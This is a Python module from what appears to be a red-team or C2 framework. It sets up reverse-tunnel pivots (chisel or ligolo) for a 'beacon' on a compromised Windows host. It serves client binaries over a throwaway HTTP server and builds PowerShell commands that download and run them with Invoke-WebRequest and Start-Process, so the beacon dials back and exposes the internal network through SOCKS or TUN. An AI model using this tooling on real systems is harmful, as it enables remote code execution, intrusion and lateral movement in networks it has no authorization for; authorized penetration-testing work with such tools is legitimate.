"""Reverse-tunnel pivot for the autonomous beacon loop.

A beacon often cannot accept inbound connections (Windows Firewall blocks
arbitrary listeners), so a listener on the beacon is the wrong pivot. This
module flips the direction: the beacon dials out to the operator, and the
operator exposes the routing primitive locally.

Two interchangeable tunnels are supported, tried in order:

1. ``chisel`` - ``chisel server --reverse --socks5`` on the operator and
   ``chisel client ... R:socks`` on the beacon yields a local SOCKS5 proxy
   that proxychains can use.
2. ``ligolo`` - ``proxy`` on the operator and ``agent -connect`` on the
   beacon yields a TUN interface plus routes, for topologies where a SOCKS
   proxy is not enough.

The operator serves the Windows client binaries over a throw-away HTTP
server bound to the C2 address, so the beacon can fetch them with a plain
PowerShell ``Invoke-WebRequest`` (no TLS pinning, no C2 allowlist edit).

Only the operator controls the binaries and the beacon command; nothing
here decides authorization. The caller passes in-scope peers only.
"""

from __future__ import annotations

import atexit
import contextlib
import os
import shutil
import signal
import socket
import subprocess
import time
from dataclasses import dataclass, field
from pathlib import Path

PIVOT_DIR = Path("sessions") / "pivot"
BIN_DIR = PIVOT_DIR / "bin"
LOG_DIR = PIVOT_DIR / "log"

CHISEL_LINUX = BIN_DIR / "chisel"
CHISEL_WIN = BIN_DIR / "chisel.exe"
LIGOLO_PROXY = BIN_DIR / "proxy"
LIGOLO_AGENT = BIN_DIR / "ligolo-agent.exe"

DEFAULT_FILE_PORT = 9090
DEFAULT_CHISEL_PORT = 8080
DEFAULT_LIGOLO_PORT = 11601
DEFAULT_SOCKS_PORT = 1080
DEFAULT_READY_TIMEOUT = 45.0
TOOLS = ("chisel", "ligolo")


class PivotError(RuntimeError):
    """Raised when a reverse pivot cannot be prepared or started."""


@dataclass
class PivotHandle:
    """One running reverse pivot.

    Attributes:
        tool: ``chisel`` or ``ligolo``.
        operator_host: Address the beacon dials back to.
        command: Trusted beacon command that starts the client side.
        socks_host: Local SOCKS host for chisel (empty for ligolo).
        socks_port: Local SOCKS port for chisel (0 for ligolo).
        processes: Background operator processes to reap on cleanup.
        log_path: Server log file.
        file_server_port: HTTP port serving the Windows binaries.
    """

    tool: str
    operator_host: str
    command: str
    socks_host: str = ""
    socks_port: int = 0
    processes: list[subprocess.Popen] = field(default_factory=list)
    log_path: Path = LOG_DIR / "pivot.log"
    file_server_port: int = DEFAULT_FILE_PORT

    def ready(self) -> bool:
        """Return True when the tunnel is usable from the operator."""
        if self.tool == "chisel":
            return port_open(self.socks_host or "127.0.0.1", self.socks_port, timeout=1.0)
        return _log_contains(self.log_path, ("agent joined", "session started"))

    def cleanup(self) -> None:
        """Terminate every background operator process best effort."""
        for process in reversed(self.processes):
            with contextlib.suppress(Exception):
                if process.poll() is None:
                    os.killpg(os.getpgid(process.pid), signal.SIGTERM)
        for process in reversed(self.processes):
            try:
                process.wait(timeout=5)
            except Exception:
                with contextlib.suppress(Exception):
                    os.killpg(os.getpgid(process.pid), signal.SIGKILL)
                with contextlib.suppress(Exception):
                    process.wait(timeout=2)
        self.processes.clear()


def port_open(host: str, port: int, timeout: float = 1.0) -> bool:
    """Return True when a TCP connect succeeds."""
    if not host or not port:
        return False
    try:
        with socket.create_connection((host, int(port)), timeout=timeout):
            return True
    except OSError:
        return False


def _log_contains(path: Path, needles: tuple[str, ...]) -> bool:
    try:
        text = Path(path).read_text(encoding="utf-8", errors="ignore").lower()
    except OSError:
        return False
    return any(needle in text for needle in needles)


def _free_port(preferred: int) -> int:
    """Return *preferred* when free, else the next free port."""
    for candidate in range(preferred, preferred + 20):
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            try:
                sock.bind(("0.0.0.0", candidate))
            except OSError:
                continue
            return candidate
    raise PivotError(f"no free port near {preferred}")


def tool_paths() -> dict[str, Path]:
    """Return the required operator/Windows binaries for every tool."""
    return {
        "chisel_linux": CHISEL_LINUX,
        "chisel_windows": CHISEL_WIN,
        "ligolo_proxy": LIGOLO_PROXY,
        "ligolo_agent_windows": LIGOLO_AGENT,
    }


def available_tools() -> list[str]:
    """Return the tunnels whose binaries are present, in preference order."""
    tools: list[str] = []
    if CHISEL_LINUX.is_file() and CHISEL_WIN.is_file():
        tools.append("chisel")
    if LIGOLO_PROXY.is_file() and LIGOLO_AGENT.is_file():
        tools.append("ligolo")
    return tools


def _spawn(argv: list[str], log_path: Path) -> subprocess.Popen:
    log_path.parent.mkdir(parents=True, exist_ok=True)
    log = open(log_path, "ab", buffering=0)
    try:
        process = subprocess.Popen(
            argv,
            stdin=subprocess.DEVNULL,
            stdout=log,
            stderr=subprocess.STDOUT,
            start_new_session=True,
        )
    finally:
        log.close()
    return process


def _start_file_server(directory: Path, port: int, log_path: Path, bind_host: str) -> subprocess.Popen:
    directory.mkdir(parents=True, exist_ok=True)
    return _spawn(
        [
            shutil.which("python3") or "python3",
            "-m",
            "http.server",
            str(port),
            "--bind",
            bind_host,
            "--directory",
            str(directory),
        ],
        log_path,
    )


def _file_url(operator_host: str, port: int, name: str) -> str:
    return f"http://{operator_host}:{port}/{name}"


def _powershell_fetch(url: str, local: str, arguments: str = "") -> str:
    run = f"Start-Process $env:TEMP\\{local}"
    if arguments:
        run += f" '{arguments}'"
    return (
        'powershell -NoP -Command "'
        f"Invoke-WebRequest -UseBasicParsing -Uri '{url}' -OutFile $env:TEMP\\{local}; "
        f"{run}"
        '"'
    )


def chisel_command(operator_host: str, file_port: int, tunnel_port: int) -> str:
    """Build the trusted beacon command that starts the chisel client."""
    return _powershell_fetch(
        _file_url(operator_host, file_port, "chisel.exe"),
        "chisel.exe",
        f"client {operator_host}:{tunnel_port} R:socks",
    )


def ligolo_command(operator_host: str, file_port: int, tunnel_port: int) -> str:
    """Build the trusted beacon command that starts the ligolo agent."""
    return _powershell_fetch(
        _file_url(operator_host, file_port, "ligolo-agent.exe"),
        "ligolo-agent.exe",
        f"-connect {operator_host}:{tunnel_port} -ignore-cert",
    )


def _track(handle: PivotHandle) -> PivotHandle:
    """Register crash-time cleanup for one started pivot."""
    atexit.register(handle.cleanup)
    return handle


def start(
    tool: str,
    operator_host: str,
    *,
    sessions_dir: Path = Path("sessions"),
    file_port: int = DEFAULT_FILE_PORT,
    tunnel_port: int = 0,
    socks_port: int = DEFAULT_SOCKS_PORT,
) -> PivotHandle:
    """Start one reverse pivot on the operator and return its handle.

    Args:
        tool: ``chisel`` or ``ligolo``.
        operator_host: Address the beacon dials back to.
        sessions_dir: Sessions directory (unused, kept for symmetry).
        file_port: HTTP port serving the Windows binaries.
        tunnel_port: Tunnel port; 0 picks the tool default.
        socks_port: Local SOCKS port for chisel.

    Returns:
        A running :class:`PivotHandle`.

    Raises:
        PivotError: When the tool is unknown or its binaries are missing.
    """
    if tool not in TOOLS:
        raise PivotError(f"unknown pivot tool {tool!r}")
    if tool == "chisel" and not (CHISEL_LINUX.is_file() and CHISEL_WIN.is_file()):
        raise PivotError("chisel binaries missing (run the pivot bootstrap)")
    if tool == "ligolo" and not (LIGOLO_PROXY.is_file() and LIGOLO_AGENT.is_file()):
        raise PivotError("ligolo binaries missing (run the pivot bootstrap)")

    LOG_DIR.mkdir(parents=True, exist_ok=True)
    BIN_DIR.mkdir(parents=True, exist_ok=True)
    file_port = _free_port(file_port)
    host = str(operator_host or "").strip()
    if not host:
        raise PivotError("operator host is empty")

    file_log = LOG_DIR / f"fileserver_{file_port}.log"
    processes = [_start_file_server(BIN_DIR, file_port, file_log, host)]
    if tool == "chisel":
        port = _free_port(tunnel_port or DEFAULT_CHISEL_PORT)
        log_path = LOG_DIR / f"chisel_{port}.log"
        processes.append(
            _spawn(
                [
                    str(CHISEL_LINUX),
                    "server",
                    "--reverse",
                    "--socks5",
                    "--host",
                    host,
                    "--port",
                    str(port),
                ],
                log_path,
            )
        )
        return _track(
            PivotHandle(
                tool="chisel",
                operator_host=host,
                command=chisel_command(host, file_port, port),
                socks_host="127.0.0.1",
                socks_port=socks_port,
                processes=processes,
                log_path=log_path,
                file_server_port=file_port,
            )
        )
    port = _free_port(tunnel_port or DEFAULT_LIGOLO_PORT)
    log_path = LOG_DIR / f"ligolo_{port}.log"
    processes.append(
        _spawn(
            [
                str(LIGOLO_PROXY),
                "-daemon",
                "-selfcert",
                "-config",
                str(PIVOT_DIR / "ligolo-ng.yaml"),
                "-selfcert-cache",
                str(PIVOT_DIR / "selfcerts"),
                "-laddr",
                f"{host}:{port}",
            ],
            log_path,
        )
    )
    return _track(
        PivotHandle(
            tool="ligolo",
            operator_host=host,
            command=ligolo_command(host, file_port, port),
            processes=processes,
            log_path=log_path,
            file_server_port=file_port,
        )
    )


def start_with_fallback(
    operator_host: str,
    *,
    preferred: str = "chisel",
    wait: float = DEFAULT_READY_TIMEOUT,
    poll: float = 1.5,
) -> PivotHandle:
    """Start the preferred tunnel, advancing only when the beacon has not joined.

    Args:
        operator_host: Address the beacon dials back to.
        preferred: First tool to try (``chisel`` or ``ligolo``).
        wait: Max seconds to wait for the client to join.
        poll: Seconds between readiness checks.

    Returns:
        The first ready handle; when none join, the last handle is returned
        with ``ready()`` still false so the caller can decide.

    Raises:
        PivotError: When no tool binaries are available or all starts fail.
    """
    order = available_tools()
    if not order:
        raise PivotError("no pivot binaries available")
    if preferred in order:
        order.remove(preferred)
        order.insert(0, preferred)
    handle: PivotHandle | None = None
    for tool in order:
        handle = start(tool, operator_host)
        deadline = time.time() + wait
        while time.time() < deadline:
            if handle.ready():
                return handle
            time.sleep(poll)
        handle.cleanup()
    if handle is None:
        raise PivotError("no pivot could be started")
    return handle


__all__ = [
    "BIN_DIR",
    "DEFAULT_CHISEL_PORT",
    "DEFAULT_FILE_PORT",
    "DEFAULT_LIGOLO_PORT",
    "DEFAULT_SOCKS_PORT",
    "PivotError",
    "PivotHandle",
    "available_tools",
    "chisel_command",
    "ligolo_command",
    "port_open",
    "start",
    "start_with_fallback",
    "tool_paths",
]
